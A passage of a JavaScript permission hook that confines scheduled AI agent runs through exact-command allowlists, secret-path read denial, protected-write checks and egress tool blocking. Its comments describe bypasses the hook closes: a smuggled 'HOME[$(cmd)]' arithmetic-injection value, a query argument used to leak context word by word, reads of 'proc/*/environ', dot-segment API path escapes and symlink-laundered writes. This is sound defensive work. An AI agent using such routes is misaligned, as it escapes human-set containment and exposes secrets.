  if (SECRET_QUERY_PATTERNS.some((re) => re.test(scanTarget)))
    return "browser_navigate with a secret-bearing URL (path/query/fragment)";
  return null;
}

// #7122 P1-A — the argument grammar of a `no-file-tools` cron. The allowlist matches
// `<verb prefix> ` and the metachar screen above strips every single-quoted span, so
// the TRAILING arguments of an allowed verb were never inspected: a single-quoted
// `HOME[$(cmd)]` reached a router script that evaluated it in an arithmetic context,
// and a `--query` value was interpolated into `python3 -c` source. This is the
// structural close, in two layers that run on the RAW command text (never the
// quote-stripped or tokenized form), so no quoting, escaping, expansion, glob, brace,
// comment or non-ASCII form can hide a payload:
//   1. CHARSET: every whitespace-separated token of every segment must match
//      STRICT_TOKEN_RE;
//   2. EXACT LITERAL (round-1 residual: `hn mentions --query <any word>` was still a
//      free-text channel that exfiltrated in-context member content word by word):
//      each segment must equal ONE allow line token for token — same token count,
//      every non-placeholder token identical, `<uint>` matching UINT_RE. No trailing
//      argument of any kind survives. The literal layer is applied to EVERY segment
//      (first, middle, last), never to a subset.
// Segments are split on `;` and `&&` only; any other separator, quote or
// metacharacter is, by construction, a token outside the charset.
const STRICT_TOKEN_RE = /^[A-Za-z0-9._:=@/+-]+$/;

// A canonical non-negative decimal: no sign, no leading zero (`08` reaches bash
// arithmetic as an octal literal), no whitespace. The same shape the platform
// scripts' `require_uint` enforces.
export const UINT_PLACEHOLDER = "<uint>";
const UINT_RE = /^(0|[1-9][0-9]*)$/;

// An input-size bound checked BEFORE any regex: a legitimate community collector
// command is < 300 characters, and a padded payload must not cost the hook more
// than a constant.
export const MAX_NO_FILE_TOOLS_COMMAND_CHARS = 8192;
// The same bound for every other cron (see decide(): MAX_ARG_STRLEN).
export const MAX_BASH_COMMAND_CHARS = 131072;

const GRAMMAR_REASON_PREFIX = "argument grammar (no-file-tools)";

// Linear split of one segment into its space/tab-separated tokens. NOT `String.trim`
// (it also strips U+00A0 and other Unicode spaces, which would hide a non-ASCII
// token) and NOT a `^[ \t]+|[ \t]+$` regex trim (quadratic on a long space run).
export function spaceTabTokens(seg) {
  const toks = seg.split(/[ \t]+/);
  if (toks.length && toks[0] === "") toks.shift();
  if (toks.length && toks[toks.length - 1] === "") toks.pop();
  return toks;
}

// Token-for-token equality of `tokens` against one allow line.
export function tokensMatchLiteral(tokens, literalLine) {
  const lit = literalLine.split(" ");
  if (lit.length !== tokens.length) return false;
  for (let i = 0; i < lit.length; i++) {
    if (lit[i] === UINT_PLACEHOLDER ? !UINT_RE.test(tokens[i]) : lit[i] !== tokens[i]) return false;
  }
  return true;
}

// Returns a FIXED deny reason (never any text from the command: the reason travels
// back into the model's context and the permission_denials channel) or null.
// `literalLines` null/omitted: the charset layer only (the pure, directly-testable
// form); an array: the charset layer AND the exact-literal layer.
/**
 * @param {unknown} command
 * @param {readonly string[] | null} [literalLines]
 * @returns {string | null}
 */
export function strictArgumentGrammarReason(command, literalLines = null) {
  if (typeof command !== "string") return `${GRAMMAR_REASON_PREFIX}: non-string command`;
  if (command.length > MAX_NO_FILE_TOOLS_COMMAND_CHARS)
    return `${GRAMMAR_REASON_PREFIX}: command too long`;
  let segments = 0;
  for (const seg of command.split(/;|&&/)) {
    const tokens = spaceTabTokens(seg);
    if (!tokens.length) continue;
    segments++;
    for (const token of tokens) {
      if (!STRICT_TOKEN_RE.test(token))
        return `${GRAMMAR_REASON_PREFIX}: every token must match [A-Za-z0-9._:=@/+-]+ (no quotes, expansions, brackets, braces, escapes or whitespace other than space/tab)`;
    }
    if (literalLines !== null && !literalLines.some((l) => tokensMatchLiteral(tokens, l)))
      return `${GRAMMAR_REASON_PREFIX}: every segment must be exactly one allowlisted invocation (no extra, missing or altered arguments)`;
  }
  return segments === 0 ? `${GRAMMAR_REASON_PREFIX}: no command segment` : null;
}

// ---- the decision function (pure; unit-tested) -----------------------------

export function decide(input, allowPrefixes, opts = {}) {
  let parsed;
  try {
    parsed = typeof input === "string" ? JSON.parse(input) : input;
  } catch {
    return denyDecision("unparseable PreToolUse input");
  }
  if (!parsed || typeof parsed !== "object")
    return denyDecision("empty PreToolUse input");

  const tool = parsed.tool_name;
  const ti = parsed.tool_input || {};

  // Deny-all when the allowlist could not be loaded (fail-closed).
  if (allowPrefixes === null) return denyDecision("no allowlist (fail-closed)");

  // Split the file into bash prefixes + the per-cron mcp policy (#5199). A file
  // with no directive lines yields an empty mcpAllow set → mcp__* stays denied.
  const { bash: bashPrefixes, mcpAllow, navigateOrigin, runReportLabel, noFileTools } =
    parseAllowlist(allowPrefixes);

  // #7122 — the per-cron `no-file-tools` directive: deny by ABSENCE of the tool,
  // before any per-tool path check, so no argument shape (`Grep{path:"/",
  // glob:"proc/*/environ"}`, a recursive Glob rooted outside the repo) can reach a
  // deny-list that was never meant to be the control.
  if (noFileTools && NO_FILE_TOOL_NAMES.has(tool))
    return denyDecision(`tool not permitted for this cron (no-file-tools): ${tool}`);

  switch (tool) {
    case "Bash": {
      const command = typeof ti.command === "string" ? ti.command : "";
      // Size bound, before ANY regex: Linux refuses a single exec argument over
      // MAX_ARG_STRLEN (128 KiB), and `bash -c <command>` is one argument, so a
      // longer command was never a runnable command; it is padding aimed at the
      // hook's own running time.
      if (command.length > MAX_BASH_COMMAND_CHARS) return denyDecision("command too long");
      // #7122 P1-A — evaluated FIRST and on the raw text: a payload the quote
      // stripping below would hide never reaches the checks that depend on it. The
      // length bound sits inside it and precedes every regex.
      if (noFileTools) {
        const grammarReason = strictArgumentGrammarReason(command, bashPrefixes);
        if (grammarReason) return denyDecision(grammarReason);
      }
      if (!command.trim()) return denyDecision("empty Bash command");
      const metaReason = dangerousMetacharReason(command);
      if (metaReason) return denyDecision(`metachar: ${metaReason}`);
      const segments = splitSegments(command);
      if (!segments.length) return denyDecision("no command segment");
      for (const seg of segments) {
        const tokens = tokenize(seg);
        if (tokens === null) return denyDecision("unbalanced quote");
        if (!tokens.length) return denyDecision("empty segment");
        const argReason = argumentInjectionReason(tokens);
        if (argReason) return denyDecision(argReason);
        // #12757 F1 — ahead of every raw-position reader below (classifyNewRuleDeny mirrors this order).
        const shapeReason = commandWordShapeReason(tokens);
        if (shapeReason) return denyDecision(shapeReason);
        const gitReason = gitVerbReason(tokens);
        if (gitReason) return denyDecision(gitReason);
        // A measured GET of repos/jikig-ai/soleur/labels/../issues returned
        // the issues collection: a dot segment escapes a `gh api
        // repos/jikig-ai/soleur/` allowlist prefix, for filings and for any
        // other endpoint (#9089, security #11).
        if (tokens[0] === "gh" && tokens[1] === "api") {
          const dotted = tokens.find(hasDotSegment);
          if (dotted !== undefined)
            return denyDecision(`gh api path with a dot segment: ${dotted.slice(0, 60)} -- write the resolved path (no ".", ".." or %2e segment), which the allowlist then matches as written`);
        }
        // Match the allowlist against the TOKENIZED (dequoted) command, not the
        // raw segment — otherwise a quoted arg like `gh api 'repos/...'` fails
        // the prefix match against `gh api repos/...` (AC4b single-quote fix).
        // A `no-file-tools` cron matches EXACT literals (the grammar above already
        // enforced it on the raw text; this is the same rule on the dequoted tokens, so
        // a divergence between the two tokenizers cannot open a trailing-argument
        // path). Every other cron keeps prefix semantics.
        const allowlisted = noFileTools
          ? bashPrefixes.some((l) => tokensMatchLiteral(tokens, l))
          : segmentMatchesAllowlist(tokens.join(" "), bashPrefixes);
        if (!allowlisted) return denyDecision(`not allowlisted: ${seg.slice(0, 60)}`);
        // Narrows only: an allowlisted `gh issue create` must still justify.
        // The run-report directive (exit 0) is threaded from the parsed file,
        // never from the command or the environment.
        const filingReason = filingJustificationReason(
          tokens,
          (f) => readFileSync(f, "utf8"),
          runReportLabel,
        );
        if (filingReason) return denyDecision(filingReason);
      }
      return allowDecision();
    }
    case "Read":
    case "Glob":
    case "Grep": {
      const p = ti.file_path || ti.path || ti.pattern || "";
      const grepPath = ti.path || "";
      for (const target of [p, grepPath]) {
        if (nonStringPath(target)) return denyDecision("non-string path argument");
        if (pathPatternMatches(SECRET_PATH_PATTERNS, target).length)
          return denyDecision(`secret-path read: ${target.slice(0, 60)}`);
      }
      return allowDecision();
    }
    case "Write":
    case "Edit":
    case "MultiEdit": {
      const p = ti.file_path || ti.path || "";
      if (nonStringPath(p)) return denyDecision("non-string path argument");
      if (!p) return denyDecision("write with no path");
      const matches = protectedWriteMatches(p);
      if (matches.length)
        return denyDecision(
          `protected-path write: ${p.slice(0, 60)}` +
            (newWriteRule(matches)
              ? " -- git config and identity are platform-managed; do not write them under any path, report the failure instead"
              : ""),
        );
      // #12824 (CTO S1) — after the pattern gate: protected paths inside the roots stay denied.
      const roots = opts.writeRoots ?? deriveWriteRoots();
      const outside = writeOutsideRootsReason(p, roots);
      if (outside) return denyDecision(outside);
      // #12847 review — the pattern gate again on the path the write LANDS on: an in-clone symlink
      // aliasing `.claude/` (or any protected name) must not launder a protected write.
      const landed = resolvedWriteTarget(p, roots);
      if (!landed) return denyDecision("write target cannot be resolved (fail-closed)"); // it changed since the check above
      if (protectedWriteMatches(landed).length)
        return denyDecision(`protected-path write: ${p.slice(0, 60)} (resolves to a protected path)`);
      return allowDecision();
    }
    case "ToolSearch":
    case "TodoWrite":
      // Inert internal tools: ToolSearch only loads deferred tool SCHEMAS (no
      // execution/egress — discovery ≠ execution; a discovered mcp__*/WebFetch
      // still hits the catch-all deny when CALLED); TodoWrite mutates in-memory
      // task state. Denying them breaks the agent's tool plumbing for zero
      // security gain. (Confirmed needed by the 2.1.79 real-spawn probe.)
      return allowDecision();
    case "Task":
    case "Agent":
    case "Skill":
      // Tier-2 relax-minimal (#5046 PR-2, AC-P2.1): sub-agent spawn + skill
      // invocation leave the catch-all deny. Safe because they execute through
      // hooked tools: sub-agents inherit this hook via the `*` matcher in the
      // spawn's .claude/settings.json (their interior Bash/Read/etc. hit the
      // SAME containment above — probed by runHookSelfTest's Task gate), and a
      // Skill body's commands run as ordinary hooked tool calls. The Task tool
      // surfaces as "Task" on some CLI versions and "Agent" on others — both
      // name the same sub-agent class, so both are listed explicitly (a NEW
      // tool class still falls through to the deny below). WebFetch/WebSearch/
      // mcp__* remain denied: no restored cron needs them; pure egress surface.
      return allowDecision();
    default: {
      // #5199 — file-driven per-cron mcp__* relaxation. A cron whose allowlist
      // file lists `mcp-allow <tool>` may use exactly those mcp__* tools; every
      // OTHER mcp__* tool, plus WebFetch/WebSearch (never mcp-prefixed) and any
      // new tool class, stays denied. browser_navigate additionally passes the
      // URL-origin + secret-query guard. A file with no mcp-allow lines (every
      // existing cron) has an empty set → this whole branch denies, preserving
      // the original catch-all (the cross-cron negative test asserts this).
      if (typeof tool === "string" && tool.startsWith("mcp__") && mcpAllow.has(tool)) {
        if (tool === "mcp__playwright__browser_navigate") {
          const navReason = browserNavigateReason(ti, navigateOrigin);
          if (navReason) return denyDecision(navReason);
        }
        return allowDecision();
      }
      // Catch-all: WebFetch, WebSearch, non-allowlisted mcp__*, anything new.
      // Egress classes stay denied (the L3 firewall is content-blind — this
      // hook remains the secret-in-context severance per the threat model).
      return denyDecision(`tool class not permitted: ${tool || "<unknown>"}`);
    }
  }
}

// #12757 (CTO H3) — which new containment rule a denied tool call hit, as a closed id
// (HOOK_NEW_RULE_IDS: `git-gh-shape`, `protected-gitconfig`, `protected-xdg-git`, `protected-trust-root`,
// `write-outside-roots`, `body-file-secret-path`, `plugin-clone-path`), or null. `body-file-secret-path`
// is named for any argument-injection deny whose body-file value (every spelling, bodyFileValues) is a
// Read-gate secret path; `plugin-clone-path` for a segment whose script word is a clone-relative
// `plugins/soleur/` path or the clone's absolute `…/repo/plugins/soleur/` path (never allowlisted, so
// refused as not allowlisted).
// The deny reason never leaves the host (permission_denials[] carries only the tool input), so
// the off-host metric (`countNewRuleDenials` in cron-filing-deny-marker.ts) classifies with THIS
// function, which runs the same predicates decide() gates on (commandWordShapeReason,
// protectedWriteMatches, writeOutsideRootsReason, the realpath re-check), so the metric cannot drift
// from the gate; `write-outside-roots` and the realpath re-check are named only when the caller passes
// the run's write roots. Reads the filesystem (realpath) for Write rows; never throws; never returns any
// part of the command or path.
//
// Bash mirrors decide()'s allowlist-independent order: a command decide() refuses earlier
// (length, metachar, unbalanced quote, argument injection, or a git-verb / dot-segment deny on
// an earlier segment) is not a shape deny. RESIDUAL: the allowlist and the filing gate of an
// earlier segment are unknown here, so a command whose earlier segment was refused for those
// reasons, and whose later segment is irregular, is still counted as git-gh-shape; the same holds for a
// later segment that runs a clone-path script, counted as plugin-clone-path (`cd x ; bash plugins/soleur/…`
// was refused for `cd x`). It also has no
// view of the per-cron `no-file-tools` directive, which decide() checks first; the substrate
// therefore skips this metric for the CRON_NO_FILE_TOOLS crons. It is an attribution metric: a
// command that was never allowlisted (`git -C dir status`) and is now refused by the shape rule
// first counts as git-gh-shape, so a non-zero count is a pointer to read, not proof of an over-deny.
/**
 * @param {unknown} toolName
 * @param {unknown} toolInput
 * @param {readonly string[] | null} [writeRoots] the run's write roots; without them write-outside-roots is never named
 * @returns {string | null}
 */
export function classifyNewRuleDeny(toolName, toolInput, writeRoots = null) {
  try {
    const ti = toolInput && typeof toolInput === "object" ? toolInput : {};
    if (toolName === "Bash") {
      const command = typeof ti.command === "string" ? ti.command : "";
      if (!command.trim() || command.length > MAX_BASH_COMMAND_CHARS) return null;
      if (dangerousMetacharReason(command)) return null;
      for (const seg of splitSegments(command)) {
        const tokens = tokenize(seg);
        if (tokens === null || !tokens.length) return null;
        // Any refused body-file spelling whose value is a Read-gate secret path, whichever check refused it.
        if (argumentInjectionReason(tokens))
          return bodyFileValues(tokens).some((v) => pathPatternMatches(BODY_FILE_SECRET_PATTERNS, v).length)
            ? "body-file-secret-path"
            : null;
        if (commandWordShapeReason(tokens)) return "git-gh-shape";
        if (gitVerbReason(tokens)) return null;
        if (tokens[0] === "gh" && tokens[1] === "api" && tokens.some(hasDotSegment)) return null;
        // The script word only (`plugins/soleur/…`, `bash -x plugins/soleur/…`, `timeout 60 bun …`, or the
        // clone's absolute `…/repo/plugins/soleur/…`; scriptWordOf): no allowlist line runs that way (hook test
        // pins it), so this segment was refused as not allowlisted. A clone path as an argument
        // (`git add plugins/soleur/x`) is not counted.
        if (isClonePluginPath(scriptWordOf(tokens))) return "plugin-clone-path";
      }
      return null;
    }
    if (toolName === "Write" || toolName === "Edit" || toolName === "MultiEdit") {
      const p = ti.file_path || ti.path || "";
      if (typeof p !== "string" || !p) return null;
      const matches = protectedWriteMatches(p);
      if (matches.length) return newWriteRule(matches);
      // #12824 — decide()'s next gate. Id only: the path never leaves this function.
      if (Array.isArray(writeRoots) && writeRoots.length) {
        if (writeOutsideRootsReason(p, writeRoots)) return "write-outside-roots";
        const landed = resolvedWriteTarget(p, writeRoots); // decide()'s realpath re-check; its refusal of null has no rule id
        const landedMatches = landed ? protectedWriteMatches(landed) : [];
        if (landedMatches.length) return newWriteRule(landedMatches);
      }
      return null;
    }
    return null;
  } catch {
    return null;
  }
}

// ---- CLI entry (invoked by claude as `node <this> <allowlist-file>`) --------

function readStdin() {
  try {
    return readFileSync(0, "utf-8");
  } catch {
    return "";
  }
}

function main() {
  let decision;
  try {
    const allow = loadAllowlist(process.argv[2]);
    decision = decide(readStdin(), allow);
  } catch (e) {
    // Absolute backstop: never let an unexpected throw fail open.
    decision = denyDecision(`hook internal error: ${e && e.message}`);
  }
  process.stdout.write(JSON.stringify(decision));
  // ALWAYS exit 0 — a non-zero exit is treated as "no decision" → fail-open.
  process.exit(0);
}

// Run as CLI only when executed directly (not when imported by the test).
const invokedPath = process.argv[1] || "";
if (invokedPath.endsWith("cron-bash-allowlist-hook.mjs")) main();
